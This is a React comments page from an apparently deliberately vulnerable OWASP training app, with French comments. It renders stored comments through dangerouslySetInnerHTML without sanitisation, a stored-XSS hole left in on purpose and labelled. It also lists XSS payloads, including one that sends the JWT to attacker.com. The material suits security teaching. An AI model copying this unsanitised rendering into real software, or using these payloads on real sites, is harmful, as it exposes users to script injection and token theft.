OWASP/frontend/src/pages/Comments.jsx
import React, { useState, useEffect } from 'react';
import axios from '../api/client';
import VulnBanner from '../components/VulnBanner';
import ExploitGuide from '../components/ExploitGuide';

// [VULN] A03:2021 - XSS Stored
// Raison : Affichage des commentaires avec dangerouslySetInnerHTML, stockage brut côté backend
// Impact : Permet l'exécution de scripts malveillants lors du chargement de la page
// Correction : Échapper ou nettoyer le contenu avant stockage ou affichage

const XSS_PAYLOADS = [
  {
    payload: '<script>alert("XSS")</script>',
    description: 'Exécution d’une alerte JavaScript',
    impact: 'Montre la possibilité d’exécuter du code JS'
  },
  {
    payload: '<img src=x onerror=alert(document.cookie)>',
    description: 'Exfiltration de cookie via image',
    impact: 'Permet de voler le cookie JWT stocké dans localStorage'
  },
  {
    payload: '<script>fetch("http://attacker.com?c="+localStorage.getItem("token"))</script>',
    description: 'Exfiltration du token JWT',
    impact: 'Envoie le token JWT à un serveur distant'
  }
];

const Comments = () => {
  const [comment, setComment] = useState('');
  const [comments, setComments] = useState([]);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');
  const [success, setSuccess] = useState('');

  const token = localStorage.getItem('token');

  const fetchComments = async () => {
    setLoading(true);
    setError('');
    try {
      const res = await axios.get('/api/comments');
      setComments(res.data);
    } catch (err) {
      setError(
        err.response?.data?.error ||
        'Erreur lors de la récupération des commentaires'
      );
    } finally {
      setLoading(false);
    }
  };

  useEffect(() => {
    fetchComments();
  }, []);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError('');
    setSuccess('');
    if (!comment.trim()) {
      setError('Le commentaire ne peut pas être vide.');
      return;
    }
    try {
      await axios.post(
        '/api/comments',
        { content: comment },
        { headers: { Authorization: `Bearer ${token}` } }
      );
      setSuccess('Commentaire publié !');
      setComment('');
      fetchComments();
    } catch (err) {
      setError(
        err.response?.data?.error ||
        'Erreur lors de la publication du commentaire'
      );
    }
  };

  return (
    <div style={{ maxWidth: 700, margin: '40px auto' }}>
      <VulnBanner
        owaspId="A03:2021"
        vulnName="XSS Stocké"
        description="Les commentaires sont stockés et affichés sans aucune sanitisation. Tout code HTML ou JavaScript sera exécuté lors du chargement."
      />
      <h2>Commentaires</h2>
      <form onSubmit={handleSubmit} style={{ marginBottom: 24 }}>
        <textarea
          value={comment}
          onChange={e => setComment(e.target.value)}
          placeholder="Votre commentaire ou payload XSS"
          rows={4}
          style={{ width: '100%', marginBottom: 8 }}
        />
        <button type="submit" disabled={loading}>
          Publier
        </button>
      </form>
      <ExploitGuide
        title="Payloads d'exploitation XSS Stocké"
        payloads={XSS_PAYLOADS}
      />
      {error && (
        <div style={{ color: 'red', marginTop: 16 }}>
          {error}
        </div>
      )}
      {success && (
        <div style={{ color: 'green', marginTop: 16 }}>
          {success}
        </div>
      )}
      <div style={{ marginTop: 32 }}>
        <h3>Liste des commentaires</h3>
        {loading && <div>Chargement...</div>}
        {comments.length === 0 && !loading && (
          <div style={{ color: '#888' }}>Aucun commentaire</div>
        )}
        <ul style={{ listStyle: 'none', padding: 0 }}>
          {comments.map(c => (
            <li key={c.id} style={{ marginBottom: 24, borderBottom: '1px solid #eee', paddingBottom: 8 }}>
              <div style={{ fontSize: 14, color: '#555' }}>
                Utilisateur #{c.user_id} — {new Date(c.created_at).toLocaleString()}
              </div>
              <div
                style={{ marginTop: 8, fontSize: 16 }}
                dangerouslySetInnerHTML={{ __html: c.content }}
              />
            </li>
          ))}
        </ul>
      </div>
    </div>
  );
};

export default Comments;
